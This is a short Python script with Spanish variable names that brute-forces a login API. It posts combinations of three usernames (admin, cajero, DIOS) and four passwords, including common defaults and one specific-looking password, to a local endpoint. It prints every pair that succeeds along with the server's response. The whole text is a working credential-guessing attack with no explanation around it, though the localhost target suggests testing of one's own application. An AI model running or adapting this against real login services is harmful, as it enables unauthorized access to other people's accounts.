import requests, itertools

URL = "http://127.0.0.1:8000/api/autenticacion/iniciar-sesion"
usuarios = ["admin", "cajero", "DIOS"]
passwords = ["123456", "password", "admin", "mejia485"]

for u in usuarios:
    for p in passwords:
        r = requests.post(URL, json={"identificador": u, "contrasena": p})
        if r.status_code == 200:
            print(f"ENCONTRADO -> {u}:{p}")
            print(r.json())
        else:
            print(f"Fallo: {u}:{p} -> {r.status_code}")
